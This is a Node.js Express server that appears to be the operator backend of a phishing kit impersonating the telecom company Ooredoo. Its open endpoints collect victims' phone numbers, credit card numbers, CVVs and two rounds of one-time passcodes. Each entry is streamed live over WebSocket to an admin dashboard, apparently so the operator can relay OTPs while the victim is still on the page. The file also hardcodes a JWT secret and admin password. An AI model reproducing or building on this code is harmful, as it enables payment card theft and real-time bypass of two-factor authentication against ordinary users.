const express = require('express');
const jwt = require('jsonwebtoken');
const cors = require('cors');
const path = require('path');
const { WebSocketServer } = require('ws');
const http = require('http');

const app = express();
const server = http.createServer(app);

const JWT_SECRET = 'tarqkw-secret-key-2024';
const PORT = process.env.PORT || 80;

const ADMIN_EMAIL = process.env.ADMIN_EMAIL || 'admin@ooredoo.com';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'Admin@123';

let clients = [];
let clientIdCounter = 1;

app.use(cors());
app.use(express.json());

app.post('/api/users/login', (req, res) => {
  const { email, password } = req.body;
  if (!email || !password) {
    return res.json({ success: false, error: 'Email and password are required' });
  }
  if (email === ADMIN_EMAIL && password === ADMIN_PASSWORD) {
    const token = jwt.sign({ id: 'admin-1', email }, JWT_SECRET, { expiresIn: '24h' });
    return res.json({ success: true, token, user: { id: 'admin-1', email } });
  }
  return res.json({ success: false, error: 'Invalid email or password' });
});

function authMiddleware(req, res, next) {
  const authHeader = req.headers.authorization;
  if (!authHeader) return res.status(401).json({ success: false, error: 'No token' });
  try {
    const token = authHeader.replace('Bearer ', '');
    jwt.verify(token, JWT_SECRET);
    next();
  } catch {
    return res.status(401).json({ success: false, error: 'Invalid token' });
  }
}

app.get('/api/users', authMiddleware, (req, res) => {
  res.json({ success: true, data: [{ id: 'admin-1', email: ADMIN_EMAIL, created_at: new Date().toISOString() }] });
});

app.get('/api/clients', authMiddleware, (req, res) => {
  const limit = parseInt(req.query.limit) || 50;
  const offset = parseInt(req.query.offset) || 0;
  const paged = clients.slice(offset, offset + limit);
  res.json({
    success: true,
    data: paged,
    pagination: { total: clients.length, limit, offset, hasMore: offset + limit < clients.length }
  });
});

app.post('/api/clients', (req, res) => {
  const { phone_number, credit } = req.body;
  const client = {
    id: `client-${clientIdCounter++}`,
    phone_number: phone_number || req.body.phone,
    credit: credit || req.body.amount,
    status: 'pending',
    created_at: new Date().toISOString(),
    payments: [],
    otps: []
  };
  clients.unshift(client);
  broadcastToAdmin({ type: 'new_client', data: client });
  res.json({ success: true, data: client });
});

app.post('/api/payments', (req, res) => {
  const { cc_number, client_id } = req.body;
  const client = clients.find(c => c.id === client_id);
  if (!client) return res.json({ success: false, error: 'Client not found' });
  const payment = {
    id: `pay-${Date.now()}`,
    cc_number,
    status: 'pending',
    created_at: new Date().toISOString(),
    ...req.body
  };
  client.payments.push(payment);
  broadcastToAdmin({ type: 'new_payment', data: { client_id, payment } });
  res.json({ success: true, data: payment });
});

app.post('/api/otps', (req, res) => {
  const { otp, client_id } = req.body;
  const client = clients.find(c => c.id === client_id);
  if (!client) return res.json({ success: false, error: 'Client not found' });
  const otpEntry = { id: `otp-${Date.now()}`, otp, status: 'pending', created_at: new Date().toISOString() };
  client.otps.push(otpEntry);
  broadcastToAdmin({ type: 'new_otp', data: { client_id, otp: otpEntry } });
  res.json({ success: true, data: otpEntry });
});

app.post('/api/otps2', (req, res) => {
  const { otp, client_id } = req.body;
  const client = clients.find(c => c.id === client_id);
  if (!client) return res.json({ success: false, error: 'Client not found' });
  const otpEntry = { id: `otp2-${Date.now()}`, otp, status: 'pending', created_at: new Date().toISOString() };
  client.otps.push(otpEntry);
  broadcastToAdmin({ type: 'new_otp2', data: { client_id, otp: otpEntry } });
  res.json({ success: true, data: otpEntry });
});

app.post('/api/cvvs', (req, res) => {
  const { cvv, client_id } = req.body;
  const client = clients.find(c => c.id === client_id);
  if (!client) return res.json({ success: false, error: 'Client not found' });
  broadcastToAdmin({ type: 'new_cvv', data: { client_id, cvv } });
  res.json({ success: true, data: { cvv, status: 'pending' } });
});

app.get('/api/events/client/:clientId', (req, res) => {
  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    Connection: 'keep-alive'
  });
  const interval = setInterval(() => res.write(':keepalive\n\n'), 30000);
  req.on('close', () => clearInterval(interval));
});

const wss = new WebSocketServer({ server, path: '/ws' });
const adminSockets = new Set();

wss.on('connection', (ws, req) => {
  const url = new URL(req.url, `http://${req.headers.host}`);
  const token = url.searchParams.get('token');
  if (token) {
    try {
      jwt.verify(token, JWT_SECRET);
      adminSockets.add(ws);
      ws.isAdmin = true;
      ws.send(JSON.stringify({ type: 'connected', message: 'WebSocket connected' }));
    } catch {}
  }
  ws.on('close', () => adminSockets.delete(ws));
});

function broadcastToAdmin(message) {
  const data = JSON.stringify(message);
  for (const ws of adminSockets) {
    if (ws.readyState === 1) ws.send(data);
  }
}

app.use(express.static(path.join(__dirname, 'public')));
app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

server.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Admin: ${ADMIN_EMAIL} / ${ADMIN_PASSWORD}`);
});
